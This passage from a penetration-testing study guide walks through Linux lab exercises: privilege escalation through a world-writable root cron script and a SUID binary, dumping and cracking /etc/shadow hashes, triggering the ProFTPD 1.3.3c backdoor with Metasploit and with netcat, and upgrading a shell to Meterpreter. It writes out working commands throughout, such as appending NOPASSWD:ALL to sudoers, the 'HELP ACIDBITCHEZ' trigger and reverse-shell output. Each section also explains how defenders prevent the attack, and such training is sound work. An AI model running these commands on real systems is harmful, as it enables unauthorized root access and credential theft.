copy-on-write let a user write to a read-only mapping. Defenders patch the
kernel. There is no configuration change that fixes it.

**Memory aid:** Dirty COW writes where it should only read, and firefart
is the cow's name.

### 3.15 Cron Jobs: Scheduled Commands

**In one line:** cron runs commands on a schedule, and a cron job owned by
root runs its command as root.

**Theory in simple words.** Linux schedules tasks with a utility called
cron. Cron is a time-based service: it wakes up every minute, checks its
lists, and runs whatever is due. A command or script configured this way
is a cron job. People use cron for backups, log rotation, updates, and
cleanup scripts. The configuration file that stores the jobs is called a
crontab, short for cron table.

The security point is simple and it is the whole attack: a cron job runs
as the user who owns it. If root owns the job, the command runs as root,
even if a normal user can edit the script the job runs.

Analogy: a building manager leaves a note every morning that says "water
the plants". Anyone who can rewrite the note can make the manager do
something else, and the manager has keys to every room.

**How it works:**

1. The cron daemon starts at boot and sleeps until the next minute
   boundary.
2. Every minute it reads the system crontab and every user crontab.
3. For each entry whose time matches, it runs the command as the owner of
   that crontab.
4. Output is mailed to the owner, or discarded if no mail is configured.
5. The job runs again at the next matching time.

**Hands-on: where the jobs live.**

| Location | Who owns it | Notes |
|----------|-------------|-------|
| `/etc/crontab` | root | System crontab, has a user field |
| `/etc/cron.d/` | root | Drop-in files, same format |
| `/var/spool/cron/crontabs/` | each user | Per-user crontabs |
| `/etc/cron.daily/` and friends | root | Run once a day, hour, week |

The format of a crontab line is five time fields followed by the command:

```text
* * * * *  command to run
| | | | |
| | | | +---- day of week (0-7, Sunday is 0 or 7)
| | | +------ month (1-12)
| | +-------- day of month (1-31)
| +---------- hour (0-23)
+------------ minute (0-59)
```

An asterisk means "every". `*/5` means every 5 units. `*/01` means every
minute, written in an unusual way.

**Hands-on: checking your own jobs.**

The notes show this on page 17:

```bash
crontab -l
```

```text
no crontab for student
```

Part by part:

- `crontab` is the tool that edits and lists cron tables.
- `-l` lists the current user's jobs.
- The message means this user has no personal jobs. It does not mean the
  system has none.

Then check the system locations:

```bash
cat /etc/crontab
ls -al /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/
```

**Hands-on: reading the user context.**

The notes also show the account and its groups on page 17:

```bash
whoami
groups student
cat /etc/passwd
```

```text
student
student : student
...
student:x:999:999:student:/home/app:/bin/sh
```

How to read it:

- `student` is a normal user. UID 999, not 0.
- `groups student` returns only `student`. No sudo, no adm, no disk. That
  means no easy group-based path, so cron or SUID is the way up.
- The `student` line in `/etc/passwd` shows home `/home/app` and shell
  `/bin/sh`. The home directory is unusual, which is worth noting.

**Useful variations:**

- List another user's crontab, if you are root:
  `crontab -u root -l`
- Watch cron run in real time: `tail -f /var/log/syslog | grep CRON`
- Find every cron file at once:
  `find /etc/cron* -type f -ls 2>/dev/null`
- Check for jobs that run scripts from writable places:
  `grep -r "sh /" /etc/cron* 2>/dev/null`

**Common mistakes and fixes:**

- Only running `crontab -l`. Fix: that shows your jobs. Root's jobs are in
  `/etc/crontab`, `/etc/cron.d/`, and `/var/spool/cron/crontabs/root`.
- Misreading the five fields. Fix: minute, hour, day of month, month, day
  of week. In that order.
- Forgetting the user field in `/etc/crontab`. Fix: system crontabs have a
  sixth field naming the user. User crontabs do not.
- Assuming a job runs now. Fix: note the schedule and wait, or trigger the
  script yourself if you can.

**Worked example.** You are `student` on `10.10.10.5`. `crontab -l` says
no crontab. You run `cat /etc/crontab` and see
`* * * * * root sh /usr/local/share/copy.sh`. The job runs every minute as
root. You check the script's permissions and find it is world-writable.
That is the next block.

**Lab question angle:** "Which cron job runs as root?" You answer with the
line from `/etc/crontab` or `/etc/cron.d/`. "How often does it run?" You
read the five time fields and answer in plain words.

**Why it works and how defenders stop it:** cron is convenient and often
configured once and forgotten. Defenders keep scripts in root-owned
directories, remove world-write permissions, and review cron entries
during hardening.

**Memory aid:** Five stars, then a command. The owner of the file is the
user who runs it.

### 3.16 Cron Job Privilege Escalation

**In one line:** find a root cron job that runs a script you can write to,
replace the script, and wait for root to run your code.

**Theory in simple words.** The notes state the condition plainly: you are
looking for cron jobs "scheduled by the root user or the files being
processed by the cron job". There are two ways in. You can edit the script
the job runs, if it is writable. Or you can edit a file the script
processes, if that file is writable and the script trusts its contents.

The lab uses the first way. A root cron job runs
`/usr/local/share/copy.sh` every minute. That script is world-writable,
mode `777`. Any user can replace its contents. The next time cron fires,
root runs whatever is in the file.

Analogy: the manager's note says "water the plants". The note is on a
public board and anyone can rewrite it. You rewrite it to say "give this
person the master key". The manager reads the board every minute and does
what it says.

**How it works:**

1. You find a cron job that runs as root.
2. You read the script it runs and check the permissions.
3. If the script is writable, you replace its contents with a command that
   grants you root.
4. You wait for the next scheduled run.
5. Root executes your command.
6. You use the new access.

**Hands-on: finding the writable script.**

The notes show this sequence on page 18. First, the home directory:

```bash
ls -al
```

```text
total 12
drwxr-xr-x 1 student student 4096 Sep 23  2018 .
drwxr-xr-x 1 root    root    4096 Sep 23  2018 ..
-rw------- 1 root    root      26 Sep 23  2018 message
```

How to read it:

- `message` is owned by root and mode `600`. You can see it exists but you
  cannot read it.
- The directory itself is owned by `student`, so you can create and delete
  files in it, but not read that one.

```bash
cat message
```

```text
cat: message: Permission denied
```

That confirms the file is protected. The next step is to find out who
touches it:

```bash
grep -rnw /usr -e "/home/student/message"
```

```text
/usr/local/share/copy.sh:2:cp /home/student/message /tmp/message
```

Part by part:

- `grep` searches text.
- `-r` recurses through directories.
- `-n` prints the line number.
- `-w` matches whole words, so `/home/student/message` does not match a
  longer path that contains it.
- `/usr` is the directory to search.
- `-e` introduces the pattern.
- `"/home/student/message"` is the string you are looking for.

Why `/usr`: scripts that run from cron usually live in system
directories, and `/usr/local` is where locally installed scripts go. The
search finds the one script that references the protected file.

Then read the script and its permissions:

```bash
ls -al /usr/local/share/copy.sh
cat /usr/local/share/copy.sh
```

```text
-rwxrwxrwx 1 root root 74 Sep 23  2018 /usr/local/share/copy.sh
#! /bin/bash
cp /home/student/message /tmp/message
chmod 644 /tmp/message
```

How to read it:

- `-rwxrwxrwx` is mode `777`. Everyone can read, write, and execute. This
  is the vulnerability.
- The owner is `root`. So when root's cron job runs it, it runs as root.
- The script copies the protected message to `/tmp` and makes the copy
  world-readable. That is why `/tmp/message` exists and why you can read
  it there.

The notes confirm the copy:

```bash
cat /tmp/message
```

```text
Hey!! you are not root :(
```

That is the original content. It is a taunt, and it tells you the copy
mechanism works.

**Hands-on: replacing the script.**

The notes overwrite the script with a command that adds `student` to
`sudoers` with no password:

```bash
printf '#!/bin/bash\necho "student ALL=NOPASSWD:ALL" >> /etc/sudoers' \
  > /usr/local/share/copy.sh
```

Part by part:

- `printf` writes formatted text. Unlike `echo`, it interprets `\n` as a
  newline.
- `'#!/bin/bash\n...'` is the new script. The first line is the shebang,
  which tells the kernel to run the file with Bash.
- `echo "student ALL=NOPASSWD:ALL"` is the command the script will run.
- `>> /etc/sudoers` appends to the sudoers file. Append, not overwrite,
  because overwriting sudoers breaks sudo for everyone.
- `> /usr/local/share/copy.sh` replaces the script's contents.

The result:

```bash
cat /usr/local/share/copy.sh
```

```text
#!/bin/bash
echo "student ALL=NOPASSWD:ALL" >> /etc/sudoers
```

Then wait for the next minute and check:

```bash
sudo -l
```

```text
Matching Defaults entries for student on attackdefense:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:
    /usr/sbin:/usr/bin:/sbin:/bin:/snap/bin

User student may run the following commands on attackdefense:
    (root) NOPASSWD: /etc/init.d/cron
    (root) NOPASSWD: ALL
```

How to read it:

- The first block is the global sudo configuration. `secure_path` limits
  which directories sudo uses to find commands.
- `(root) NOPASSWD: /etc/init.d/cron` was already there. It lets student
  restart cron as root, which is a hint that cron is the intended path.
- `(root) NOPASSWD: ALL` is the line your script added. It means student
  can run any command as root without a password.

Then:

```bash
sudo su
```

```text
root@attackdefense:/# whoami
root
```

`sudo su` starts a root shell. The `#` prompt confirms it.

**Hands-on: the flag and the schedule.**

The notes read the flag and then look at root's crontab on page 19:

```bash
cat flag
crontab -l
```

```text
697914df7a07bb9b718c8ed258150164
*/01 * * * *    sh /usr/local/share/copy.sh
```

How to read it:

- The flag is the 32-character hex string.
- `*/01 * * * *` means every minute. `*/01` is the same as `*` here.
- `sh /usr/local/share/copy.sh` is the command. It runs the script you
  replaced.

**Useful variations:**

- If the script is not writable but the directory is, delete it and create
  a new one with the same name.
- If the script reads a file you can write, change the file instead. A
  backup script that runs
  `tar czf /backup/$(cat /home/user/name).tar.gz /var/www` can be abused
  by changing `name`.
- If the job runs a binary from a relative path, use PATH hijacking.
- If you cannot wait, check whether you can restart cron yourself. The
  `sudo -l` output above shows student can run `/etc/init.d/cron`.

**Common mistakes and fixes:**

- Overwriting `/etc/sudoers` instead of appending. Fix: use `>>`, never
  `>`.
- Writing a script without a shebang. Fix: start with `#!/bin/bash`, or
  cron may run it with `sh` and your syntax may fail.
- Forgetting that cron needs a minute. Fix: wait, or trigger the job
  yourself.
- Leaving the replaced script in place. Fix: restore the original content
  after you have root, so the box behaves normally for the next task.

**Worked example.** You are `student` on `10.10.10.5`. You find
`/usr/local/share/copy.sh`, mode `777`, run by root every minute. You
overwrite it with a sudoers line, wait 60 seconds, run `sudo -l`, see
`NOPASSWD: ALL`, run `sudo su`, and read `/root/flag`. You then restore the
script from your notes so the host stays usable.

**Lab question angle:** "Which script does the root cron job run?" You
answer `/usr/local/share/copy.sh`. "Why can you modify it?" You answer
because its mode is `777`. "What is the flag in `/root`?" You answer the
32-character string.

**Why it works and how defenders stop it:** a privileged job executes a
file that unprivileged users can write. Defenders make scripts owned by
root with mode `755`, keep them in root-owned directories, and never let
cron run anything from `/tmp` or a home directory.

**Memory aid:** Root runs it, you can write it, root runs your code.

### 3.17 SUID Binaries: Running as the Owner

**In one line:** a SUID binary runs with the permissions of its owner, so
a root-owned SUID binary runs as root even when you start it.

**Theory in simple words.** Linux has three basic file permissions: read,
write, and execute. It also has special permissions for specific
situations. One of them is SUID, which stands for Set Owner User ID. When
SUID is set on a file, anyone who executes it runs it with the permissions
of the file's owner, not their own.

The notes explain the purpose: SUID lets unprivileged users run specific
programs with root permissions. The classic example is `passwd`, which
needs to write `/etc/shadow` and therefore must run as root. The notes
also make an important distinction: the elevated privilege applies only
while that program runs. It does not make you root. But if the program is
badly written, you can make it do something root-level on your behalf.

Analogy: a company badge that only opens the server room door. You cannot
keep the badge. You can only walk through the door while holding it. If
the door has a side exit into the vault, the badge effectively opens the
vault too.

**How it works:**

1. A file has the SUID bit set and is owned by root.
2. You execute it as a normal user.
3. The kernel sets the process's effective UID to the file owner's UID,
   which is 0.
4. The program runs with root's permissions for its lifetime.
5. When it exits, your shell is back to your normal UID.

**Hands-on: finding SUID files.**

```bash
find / -perm -u=s -type f 2>/dev/null
```

Part by part:

- `find` walks the filesystem.
- `/` starts at the root, so it searches everything.
- `-perm -u=s` matches files where the user execute bit is also the SUID
  bit. The leading `-` means "at least these bits".
- `-type f` limits results to regular files, not directories.
- `2>/dev/null` discards permission-denied errors, which would otherwise
  flood the output.

A shorter alternative that prints details:

```bash
find / -perm -4000 -type f -exec ls -al {} \; 2>/dev/null
```

`-4000` is the octal form of the SUID bit. `-exec ls -al {} \;` runs
`ls -al` on each result so you see the owner and mode.

**Hands-on: reading a SUID binary.**

The notes show this on page 21:

```bash
file welcome
```

```text
welcome: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV),
dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2,
for GNU/Linux 3.2.0,
BuildID[sha1]=199bc8fd6e66e29f770cdc98ece1b95484f34ffca, not stripped
```

The original is one line. It is wrapped here for width.

Part by part:

- `file` identifies a file's type by reading its header.
- `setuid` is the key word. It confirms the SUID bit is set.
- `ELF 64-bit LSB shared object, x86-64` means a 64-bit Linux executable.
- `dynamically linked` means it uses shared libraries at runtime.
- `interpreter /lib64/ld-linux-x86-64.so.2` is the dynamic loader.
- `not stripped` means symbol names are still present, which makes the
  binary easier to read.
- `BuildID` is a unique build identifier.

Then look at the strings inside:

```bash
strings welcome
```

```text
/lib64/ld-linux-x86-64.so.2
libc.so.6
setuid
system
__cxa_finalize
__libc_start_main
greetings
GCC: (Ubuntu 7.3.0-16ubuntu3) 7.3.8
welcome.c
```

How to read it:

- `setuid` and `system` are library calls. `setuid` changes the process
  UID. `system` runs a shell command. Together they are the classic
  pattern of a program that drops to a user and then runs something.
- `greetings` is a string that is not a standard library name. It is
  almost certainly a command or a file the program uses.
- `welcome.c` is the source file name, left in the binary because it is
  not stripped.
- The rest are compiler and runtime artefacts. Ignore them.

The presence of `system` plus a non-standard string is the finding. The
program runs a command named `greetings`, and it does so while running as
root.

**Useful variations:**

- Compare against GTFOBins. The site lists SUID-capable binaries and the
  exact command to abuse each one.
- Check for SUID on scripts. Linux usually ignores SUID on scripts, but
  some systems honour it.
- Look for SUID binaries in unusual places:
  `find / -perm -4000 -type f 2>/dev/null | grep -v -E`
  `"^/(bin|usr/bin|sbin|usr/sbin)"`.
  Anything outside the standard directories deserves a look.
- Check the owner. A SUID binary owned by a normal user is not useful for
  root escalation.

**Common mistakes and fixes:**

- Searching only `/usr/bin`. Fix: search from `/`. The interesting binary
  is often in a home directory or `/opt`.
- Forgetting `2>/dev/null`. Fix: add it, or the output is unreadable.
- Confusing SUID with SGID. Fix: SUID is `u=s` or `4000`. SGID is `g=s` or
  `2000` and gives you the group, not the user.
- Assuming every SUID binary is exploitable. Fix: most are not. Look for
  one that calls another program, reads a config file, or runs a shell.

**Worked example.** You run the find command on `10.10.10.5` and see
`/home/student/welcome` with mode `-rwsr-xr-x` and owner root. You run
`file welcome` and see `setuid`. You run `strings welcome` and see
`system` and `greetings`. You check the directory and see a file named
`greetings` that you own. That is the next block.

**Lab question angle:** "Find a SUID binary on the target." You answer
with the path and the mode from `find`. "What does it do?" You answer from
`strings`, naming the library calls and the suspicious string.

**Why it works and how defenders stop it:** SUID exists so programs can
do one privileged job. A program that does more than that job, or that
trusts its environment, hands out more privilege than intended. Defenders
audit SUID files, remove the bit where it is not needed, and mount user
home directories with `nosuid`.

**Memory aid:** SUID means "run as the owner". If the owner is root, you
run as root.

### 3.18 SUID Privilege Escalation

**In one line:** the SUID binary calls a program by a relative name, so
you replace that program with a shell and the binary runs your shell as
root.

**Theory in simple words.** The binary `welcome` runs as root because it
has the SUID bit and root owns it. Inside, it calls `system("greetings")`
or something equivalent. The argument is a bare name, not a full path.
When a program calls a command by a bare name, the shell searches the
`PATH` directories in order and runs the first match.

The `PATH` is an environment variable that lists directories to search.
Your shell sets it. You can change it. If the current directory or a
directory you control comes before the system directories, your file wins.

In the lab, `greetings` is a file in the same directory as `welcome`. The
notes delete it and replace it with a copy of `/bin/bash`. When `welcome`
runs as root and calls `greetings`, it runs your copy of Bash as root.

Analogy: the manager's note says "ask the assistant". You fire the
assistant and hire yourself under the same name. The manager asks you, and
the manager has keys.

**How it works:**

1. `welcome` has SUID and is owned by root.
2. It calls `greetings` without a full path.
3. The shell resolves `greetings` through `PATH`.
4. The current directory or a writable directory is in `PATH`, or the
   program uses a relative path.
5. You replace `greetings` with `/bin/bash`.
6. `welcome` runs your Bash with effective UID 0.
7. Bash, started this way, keeps the effective UID and gives you a root
   shell.

**Hands-on: the sequence from the notes.**

```bash
rm greetings
cp /bin/bash greetings
ls
./welcome
```

```text
greetings  welcome
root@attackdefense:~# id
uid=0(root) gid=999(student) groups=999(student)
root@attackdefense:~# whoami
root
```

Part by part:

- `rm greetings` deletes the original file. The prompt asks for
  confirmation because the file is write-protected. Answer `y`.
- `cp /bin/bash greetings` puts a copy of Bash in its place. The name is
  what matters, not the content.
- `ls` confirms both files are present.
- `./welcome` runs the SUID binary.
- The prompt changes to `root@attackdefense:~#`. The binary ran your Bash
  as root.

How to read `id`:

- `uid=0(root)` is the real UID. It is 0, so you are root.
- `gid=999(student)` is the group ID. It stayed as student, because SUID
  changes the user, not the group.
- `groups=999(student)` confirms the supplementary group is unchanged.

That mix looks odd but it is correct. You are root with a student group.
Everything that checks UID sees root.

Then the notes read the shadow file:

```bash
cat /etc/shadow
```

```text
root:*:17764:0:99999:7:::
daemon:*:17764:0:99999:7:::
...
student:!:17796::::::
```

How to read it:

- Seven fields: username, hash, last change, minimum age, maximum age,
  warning period, inactivity period.
- `root:*` means the root account has no usable password hash. The `*` is
  a placeholder that cannot match any password. Root logs in another way,
  or not at all.
- `student:!` means the account is locked. The `!` prefix disables the
  password.
- On a host where the hashes are real, this file is where you get them.
  See block 3.19.

**Useful variations:**

- If the binary calls a command by absolute path, look for a different
  weakness: a writable config file, a library it loads, or a command-line
  argument it passes to a shell.
- If the binary is a standard tool, check GTFOBins. `find`, `vim`, `less`,
  `nmap`, `python`, and many others have known SUID escapes.
- If `PATH` does not include the current directory, set it yourself:
  `export PATH=.:$PATH` then run the binary.
- If the binary drops privileges before calling the command, the trick
  fails. Look for another SUID file.

**Common mistakes and fixes:**

- Replacing the file but keeping the old one in `PATH` first. Fix: check
  `echo $PATH` and put your directory first.
- Copying a shell that drops privileges. Fix: use `/bin/bash`, not
  `/bin/sh`, on systems where `sh` is `dash`. Bash keeps the effective UID
  when started this way.
- Forgetting the SUID binary must stay SUID. Fix: do not copy `welcome`
  and run the copy. Run the original.
- Expecting `gid=0`. Fix: SUID changes the user only. The group stays.

**Worked example.** You find `/home/student/welcome`, SUID, owned by root.
`strings` shows `system` and `greetings`. You `rm greetings`, `cp /bin/bash
greetings`, and run `./welcome`. You get `uid=0(root)`. You read
`/etc/shadow`, copy the root hash, and move to cracking in block 3.19.

**Lab question angle:** "How do you escalate with the SUID binary?" You
describe replacing the called program with a shell. "What is the UID after
exploitation?" You answer 0. "Why does the group stay the same?" You
explain that SUID changes the effective user ID only.

**Why it works and how defenders stop it:** the program trusts its
environment and calls a command by a relative name. Defenders use
absolute paths inside privileged programs, clear the environment before
calling external commands, and remove unnecessary SUID bits.

**Memory aid:** SUID plus relative call equals your file, root's
privileges.

### 3.19 Linux Password Hashes

**In one line:** `/etc/passwd` is readable by everyone and `/etc/shadow`
holds the hashes and is readable only by root.

**Theory in simple words.** Linux is multi-user. Many accounts can use the
system at once, and each one is an access vector. Account information
lives in two files. `/etc/passwd` holds the account list: username, UID,
GID, description, home directory, and login shell. It is readable by any
user, because programs need it to map UIDs to names.

The password hashes are not in `/etc/passwd`. They are in `/etc/shadow`,
which only root can read. That separation is a security feature: if the
hashes were world-readable, any user could copy them and crack them
offline. The `x` in the second field of `/etc/passwd` is a pointer to the
shadow file.

Analogy: `/etc/passwd` is the staff directory on the wall. `/etc/shadow`
is the safe in the manager's office that holds everyone's door codes.

**How it works:**

1. You get root, usually through a kernel exploit, cron, or SUID.
2. You read `/etc/shadow`.
3. Each line has a username and a hash.
4. The hash format tells you the algorithm.
5. You copy the hash to your machine and crack it offline.
6. The plaintext is a password you can reuse.

**Hands-on: the hash format.**

The notes give this table on page 22:

| Value | Hashing Algorithm |
|-------|-------------------|
| $1 | MD5 |
| $2 | Blowfish |
| $5 | SHA-256 |
| $6 | SHA-512 |

The number sits between the first and second `$` in the hash. A hash that
starts with `$6$` is SHA-512. A hash that starts with `$1$` is MD5, which
is fast and therefore easy to crack.

A full shadow line looks like this:

```text
root:$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9...:0:0:root:/root:/bin/bash
```

The hash is truncated here for width. The real one is 86 characters and
appears in full in block 3.21.

Part by part:

- `root` is the username.
- `$6$` is the algorithm marker. SHA-512.
- `sgewtGbw` is the salt. A random value mixed into the hash so two users
  with the same password get different hashes.
- The long string after the next `$` is the hash itself.
- `0:0` is the last change date and minimum age in days.
- `99999` is the maximum age.
- `7` is the warning period.
- The empty fields are inactivity and expiry, unset.
- `/root:/bin/bash` is the home directory and shell, copied from
  `/etc/passwd` for convenience.

**Hands-on: reading the shadow file as root.**

```bash
cat /etc/shadow
```

```text
root:*:17764:0:99999:7:::
daemon:*:17764:0:99999:7:::
bin:*:17764:0:99999:7:::
...
student:!:17796::::::
```

How to read it:

- `*` means no password hash. The account cannot authenticate with a
  password.
- `!` means locked. The account is disabled.
- A real hash starts with `$`. That is the account worth cracking.
- If every line is `*` or `!`, this host has no crackable password. Look
  for application config files, SSH keys, or database credentials instead.

**Hands-on: cracking the hash.**

Two tools do this. John the Ripper is the one the course uses inside
Metasploit. Hashcat is faster on a GPU. The command for John:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Part by part:

- `john` is John the Ripper.
- `--wordlist=` points at a dictionary. `rockyou.txt` is the standard
  Kali list.
- `hash.txt` holds the hash, one per line, in the format
  `user:hash`.

For a SHA-512 crypt hash, John detects the format automatically. If it
does not, add `--format=sha512crypt`. For Hashcat, the mode is 1800:

```bash
hashcat -m 1800 hash.txt /usr/share/wordlists/rockyou.txt
```

`-m 1800` selects sha512crypt. Hashcat needs a GPU or a CPU backend to be
useful. John is fine for a handful of hashes.

**Useful variations:**

- Combine the passwd and shadow files into one crackable file with
  `unshadow`:
  `unshadow /etc/passwd /etc/shadow > combined.txt`
- Show cracked passwords after a run: `john --show hash.txt`.
- Use rules to catch variations: `john --wordlist=rockyou.txt --rules`.
- Crack a single hash with a mask when you know the pattern:
  `hashcat -m 1800 -a 3 hash.txt ?u?l?l?l?d?d?d?d`.

**Common mistakes and fixes:**

- Trying to read `/etc/shadow` as a normal user. Fix: you need root. Use
  one of the escalation paths first.
- Copying only the hash and not the username. Fix: keep the
  `user:hash` format so John can report who the password belongs to.
- Using the wrong format. Fix: check the `$` prefix and set the format
  explicitly if auto-detection fails.
- Expecting every hash to crack. Fix: strong passwords do not appear in
  wordlists. Move on and use the access you already have.

**Worked example.** You are root on `10.10.10.5`. You `cat /etc/shadow`
and see `root:$6$...`. You copy the line into `hash.txt` on Kali, run
`john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`, and get
`password`. You now have the root password in plaintext, which is useful
for password reuse on other hosts even though you already have root here.

**Lab question angle:** "What hashing algorithm does the root hash use?"
You read the prefix and answer SHA-512. "What is the root password?" You
crack the hash and report the plaintext. "Why can a normal user read
`/etc/passwd` but not `/etc/shadow`?" You explain the split and the `x`
placeholder.

**Why it works and how defenders stop it:** hashes are offline-checkable,
so a weak password falls to a dictionary. Defenders enforce long
passwords, use strong algorithms such as SHA-512 or yescrypt, enable
shadow permissions correctly, and rotate credentials after a breach.

**Memory aid:** Passwd is public, shadow is secret. The dollar number
names the algorithm.

### 3.20 ProFTPD 1.3.3c: Detect and Exploit the Backdoor

**In one line:** ProFTPD 1.3.3c shipped with a backdoor that opens a root
shell when it receives one specific command on port 21.

**Theory in simple words.** ProFTPD is an FTP server, an alternative to
vsftpd and pure-ftpd. Version 1.3.3c is special: the source archive on the
project's distribution server was replaced by attackers in 2010, and the
replacement contained a backdoor. Anyone who downloaded and installed that
archive ran a server with a hidden feature.

The feature is a trigger string. When the server receives
`HELP ACIDBITCHEZ` as an FTP command, it starts a shell bound to port 6200
and runs it as root. No username, no password, no exploit code. One
command.

Analogy: a vending machine that was shipped with a secret button. Press
the right sequence and the front panel opens. Nothing is broken. The
button was put there on purpose.

**How it works:**

1. You scan the host and see port 21 with the banner `ProFTPD 1.3.3c`.
2. You confirm the backdoor with Nmap's `ftp-proftpd-backdoor` script, or
   you go straight to Metasploit.
3. Metasploit connects to port 21 and sends the trigger command.
4. The daemon spawns a root shell on port 6200.
5. Metasploit connects to that shell and wraps it in a session.
6. You have a root command shell.

**Hands-on: fingerprinting the service.**

You saw `nmap -sV` in block 3.1, so only the result matters here:

```bash
nmap -sV 192.44.156.3
```

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     ProFTPD 1.3.3c
MAC Address: 02:42:C0:2C:9C:03 (Unknown)
Service Info: OS: Unix
```

`ProFTPD 1.3.3c` is the whole finding. That exact version is the
backdoored one.

**Hands-on: the Metasploit module.**

Start Metasploit and select the module:

```bash
msfconsole -q
use exploit/unix/ftp/proftpd_133c_backdoor
show options
```

```text
Module options (exploit/unix/ftp/proftpd_133c_backdoor):

   Name    Current Setting  Required  Description
   ----    ---------------  --------  -----------
   RHOSTS  192.44.156.3     yes       The target host(s)
   RPORT   21               yes       The target port (TCP)

Exploit target:

   Id  Name
   --  ----
   0   Automatic
```

Part by part:

- `msfconsole -q` starts Metasploit without the banner. `-q` means quiet.
- `use` selects a module and changes the prompt to show it.
- `show options` lists what the module needs. `Required: yes` means you
  must set it.
- `RHOSTS` is the target. It is already set here because the notes had it
  set earlier.
- `RPORT` is 21, the FTP port.
- `Exploit target: Automatic` means the module handles the target type
  itself. There is nothing to choose.

Set the target and run:

```bash
set RHOSTS 192.44.156.3
exploit
```

```text
RHOSTS => 192.44.156.3
[*] Started reverse TCP double handler on 192.44.156.2:4444
[*] 192.44.156.3:21 - Sending Backdoor Command
[*] Accepted the first client connection...
[*] Accepted the second client connection...
[*] Command: echo pbyhX6B9ntonv0gj;
[*] Writing to socket A
[*] Writing to socket B
[*] Reading from sockets...
[*] Reading from socket A
[*] A: "pbyhX6B9ntonv0gj\r\n"
[*] Matching...
[*] B is input...
[*] Command shell session 1 opened
    (192.44.156.2:4444 -> 192.44.156.3:44088) at 2022-01-03 01:18:37
```

How to read it:

- `Started reverse TCP double handler` means Metasploit is listening for
  the shell to connect back.
- `Sending Backdoor Command` is the trigger. This is the line that proves
  the module reached the backdoor.
- `Accepted the first client connection` and `the second` are the two
  sockets the handler uses to verify the shell.
- `Command: echo pbyhX6B9ntonv0gj;` is a random string the handler sends
  to the shell.
- `A: "pbyhX6B9ntonv0gj\r\n"` is the shell echoing it back. The match
  proves the shell is live and not a banner.
- `Command shell session 1 opened` is the result. You have a shell.
- The arrow shows the direction: your host `192.44.156.2` port 4444 to the
  target `192.44.156.3` port 44088.

**Useful variations:**

Manual exploitation with Netcat, no Metasploit:

```bash
printf 'HELP ACIDBITCHEZ\r\n' | nc 192.44.156.3 21
nc 192.44.156.3 6200
```

The first command sends the trigger. The second connects to the shell on
port 6200. If the shell is there, you get a prompt.

Other variations:

- Confirm with Nmap before exploiting:
  `nmap -p 21 --script ftp-proftpd-backdoor 192.44.156.3`
- Use a different payload: `set payload cmd/unix/reverse_bash` or another
  `cmd/unix` payload. The module supports command shells, not Meterpreter
  directly.

**Common mistakes and fixes:**

- Using a Meterpreter payload. Fix: this module works with `cmd/unix`
  payloads. Upgrade the shell afterwards, as in block 3.21.
- Forgetting `set RHOSTS`. Fix: `show options` marks required fields. If
  RHOSTS is empty, the module refuses to run.
- Assuming every ProFTPD is vulnerable. Fix: only 1.3.3c from the
  compromised archive. Check the exact banner.
- Running the trigger twice. Fix: the first run may leave a shell on 6200.
  A second trigger can fail because the port is taken.

**Worked example.** You scan `10.10.10.5` and see `ProFTPD 1.3.3c` on port
21. You start `msfconsole -q`, `use
exploit/unix/ftp/proftpd_133c_backdoor`, `set RHOSTS 10.10.10.5`, and
`exploit`. You get a command shell session. You run `id` and see
`uid=0(root)`. You are root on the first try, with no password and no
exploit development.

**Lab question angle:** "What version of ProFTPD is running?" You answer
from the Nmap banner. "What is the backdoor trigger?" You answer
`HELP ACIDBITCHEZ`. "What port does the backdoor shell listen on?" You
answer 6200.

**Why it works and how defenders stop it:** the binary itself contains the
backdoor, so no configuration change removes it. Defenders verify
checksums and signatures of downloaded software, and upgrade off 1.3.3c.

**Memory aid:** 1.3.3c, one command, root shell.

### 3.21 Shell to Meterpreter and the Linux Hashdump

**In one line:** a plain command shell cannot run post modules, so you
upgrade it to Meterpreter and then dump the password hashes.

**Theory in simple words.** Metasploit has two kinds of session. A command
shell is a raw pipe to `/bin/sh` on the target. It runs commands, but it
cannot use Meterpreter features such as `sysinfo`, `getuid`, file
download, or port forwarding. A Meterpreter session is an in-memory agent
with those features.

Post modules, including the hashdump module, expect a Meterpreter session.
The `sessions -u` command upgrades a shell in place: it uploads a stager,
runs it, and opens a new Meterpreter session next to the old one.

Analogy: a command shell is a phone call. Meterpreter is a video call with
screen sharing. Same person, more channels.

**How it works:**

1. You have a command shell session, for example session 1.
2. `sessions -u 1` runs the `shell_to_meterpreter` post module.
3. The module starts a handler on a new port.
4. It sends a stager to the target and runs it.
5. The stager connects back and becomes a Meterpreter session.
6. You now have both sessions. Use the Meterpreter one for post modules.

**Hands-on: the upgrade.**

```bash
sessions -u 1
```

```text
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.44.156.2:4433
[*] Sending stage (980808 bytes) to 192.44.156.3
[*] Meterpreter session 2 opened
    (192.44.156.2:4433 -> 192.44.156.3:34636) at 2022-01-03 01:19:28
[-] Error: Unable to execute the following command:
    "echo -n f0VMRgEBAQAAAAAAAAAAAATAAWABAAAAVTAECDQAAAAA...
[-] Output: "[1] 38"
```

Part by part:

- `sessions -u 1` upgrades session 1.
- `shell_to_meterpreter` is the post module that does the work.
- `Started reverse TCP handler on 192.44.156.2:4433` is the new listener.
- `Sending stage (980808 bytes)` is the Meterpreter payload, about 1 MB.
- `Meterpreter session 2 opened` is the success line.
- The `[-] Error` line is the stager's fallback path failing. The payload
  was written to `/tmp/BZmtE.b64`, decoded with base64, openssl, python, or
  perl, and executed from `/tmp/RUSkv`. One of those attempts returned an
  error, but the session still opened. The `Output: "[1] 38"` is a shell
  job number, not a failure of the session.
- The long base64 blob is elided in the notes. It is the encoded payload
  and carries no lesson content.

Confirm both sessions:

```bash
sessions
```

```text
Active sessions

 Id  Name         Type          Information
 --  ----         ----          -----------
 1   shell        cmd/unix      192.44.156.2:4444 -> 192.44.156.3:44088
 2   meterpreter  x86/linux     no-user @ victim-1 (uid=0, gid=0)
```

How to read it:

- Session 1 is the original shell. It stays open.
- Session 2 is Meterpreter. `uid=0, gid=0` confirms root.
